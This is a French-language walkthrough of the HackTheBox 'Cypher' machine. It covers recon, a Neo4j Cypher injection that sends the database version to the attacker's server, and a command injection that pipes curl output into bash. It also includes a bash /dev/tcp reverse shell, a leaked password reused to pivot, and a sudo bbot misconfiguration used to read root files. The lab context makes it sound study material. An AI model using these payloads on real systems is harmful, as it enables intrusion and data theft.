---
description: >-
  Cypher HackTheBox Medium Linux machine writeup covering Java .jar file reverse engineering with JD-GUI, Vulnerability analysis of custom Java code, Cypher injection in Neo4j, and remote code execution (RCE) through unsanitized input, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Cypher HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/650" %}

{% hint style="warning" %}
**Skills:**

* Java .jar file reverse engineering with JD-GUI
* Vulnerability analysis of custom Java code
* Cypher injection in Neo4j
* Remote Code Execution (RCE) through unsanitized input
* Post-exploitation enumeration and credential reuse
* Privilege escalation through misconfigured sudo permissions
* Secure flag extraction and cleanup procedures
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (522).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (523).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.57 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (524).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.57 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (525).png" alt=""><figcaption></figcaption></figure>

On ajoute ensuite l'IP à notre fichier `/etc/hosts` :

<figure><img src="../../../.gitbook/assets/image (526).png" alt="" width="563"><figcaption></figcaption></figure>

### Analyse Web - Port 80 (HTTP)

<figure><img src="../../../.gitbook/assets/image (527).png" alt=""><figcaption></figcaption></figure>

On utilise **Gobuster** pour énumérer les répertoires :

```bash
gobuster dir -u http://cypher.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (529).png" alt=""><figcaption></figcaption></figure>

Dans le répertoire `/testing`, on trouve un fichier `.jar`. On l’extrait :

<figure><img src="../../../.gitbook/assets/image (530).png" alt=""><figcaption></figcaption></figure>

On observe la structure avec `tree` et on ouvre le `.jar` avec **JD-GUI**.

```bash
unzip custom-apoc-extension-1.0-SNAPSHOT.jar -d testing
```

<figure><img src="../../../.gitbook/assets/image (531).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (532).png" alt=""><figcaption></figcaption></figure>

On découvre une commande vulnérable :

```java
String[] command = { "/bin/sh", "-c", "curl -s -o /dev/null --connect-timeout 1 -w %{http_code} " + url };
```

<figure><img src="../../../.gitbook/assets/image (533).png" alt=""><figcaption></figcaption></figure>

**Vulnerability** : l’URL n’est pas échappée, ce qui permet une **injection de commandes shell**.

## Injection Neo4j Cypher

Un formulaire de login est vulnérable. Une erreur s’affiche lorsqu’on entre `'`.

<figure><img src="../../../.gitbook/assets/image (528).png" alt=""><figcaption></figcaption></figure>

On injecte un payload Cypher pour récupérer la version de Neo4j :

{% code overflow="wrap" %}
```json
{
  "username": "' OR 1=1 WITH 1 AS a CALL dbms.components() YIELD versions UNWIND versions AS version LOAD CSV FROM 'http://10.10.14.90/?v=' + version AS l RETURN 0 AS _0 //",
  "password": "test"
}
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (512).png" alt=""><figcaption></figcaption></figure>

Sur notre serveur, on reçoit la requête :

```bash
python3 -m http.server 80
# --> 5.24.1
```

<figure><img src="../../../.gitbook/assets/image (511).png" alt=""><figcaption></figcaption></figure>

### RCE via appel à `custom.getUrlStatusCode()`

<figure><img src="../../../.gitbook/assets/image (513).png" alt=""><figcaption></figcaption></figure>

On place un reverse shell dans `index.html` :

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.80/443 0>&1
```

On place un reverse shell dans `index.html` :

```bash
nc -nlvp 443
```

Utilisez l'injection conjointe pour appeler ce **custom.getUrlStatusCode**

```bash
{
  "username": "admin' return h.value AS value  UNION CALL custom.getUrlStatusCode(\"127.0.0.1;curl 10.10.14.90/index.html | bash;\") YIELD statusCode AS value  RETURN value ; //",
  "password": "test"
}
```

<figure><img src="../../../.gitbook/assets/image (514).png" alt=""><figcaption></figcaption></figure>

#### Amélioration du shell :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Pivoting - User Graphasm

Dans `/home/graphasm/`, on trouve un fichier `pwn.py` contenant un mot de passe

<figure><img src="../../../.gitbook/assets/image (515).png" alt=""><figcaption></figcaption></figure>

* cU4btyib.20xtCMCXkBmerhK

#### Réutilisation de mot de passe

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (516).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### Sudo - bbot (binary)

Vérification des droits sudo :

```bash
sudo -l 
```

L’utilisateur peut exécuter `/usr/local/bin/bbot` en root.

<figure><img src="../../../.gitbook/assets/image (517).png" alt=""><figcaption></figcaption></figure>

Contenu de `/usr/local/bin/bbot` :

```python
#!/opt/pipx/venvs/bbot/bin/python
# -*- coding: utf-8 -*-
import re
import sys
from bbot.cli import main
if __name__ == '__main__':
    sys.argv[0] = re.sub(r'(-script\.pyw|\.exe)?$', '', sys.argv[0])
    sys.exit(main())
```

<figure><img src="../../../.gitbook/assets/image (519).png" alt=""><figcaption></figcaption></figure>

### Exploitation :

Ce script transmet simplement les arguments à la fonction principale de `bbot`. Comme nous pouvons contrôler les arguments fournis, nous pouvons exploiter une fonctionnalité de `bbot` pour lire n’importe quel fichier — y compris ceux qui sont accessibles uniquement par l’utilisateur **root**.

Après avoir consulté l’aide ou la documentation d’utilisation de `bbot`, nous avons identifié des options permettant de spécifier un fichier cible ainsi qu’un répertoire de sortie :

```bash
sudo /usr/local/bin/bbot -t /root/root.txt -o /tmp/root -d
```

**Explication :**

* `-t /root/root.txt` : définit le fichier cible à traiter.
* `-o /tmp/root` : spécifie le répertoire de sortie (là où les résultats seront stockés).
* `-d` : active le mode débogage, au cas où des informations supplémentaires seraient nécessaires.

Comme le script s’exécute avec les privilèges **root** et qu’aucune validation des entrées n’est effectuée, cela nous permet de lire des fichiers arbitraires, y compris le fichier final contenant le **flag root**.

<figure><img src="../../../.gitbook/assets/image (521).png" alt=""><figcaption></figcaption></figure>

<div align="center" data-full-width="false"><figure><img src="../../../.gitbook/assets/image (518).png" alt=""><figcaption></figcaption></figure></div>
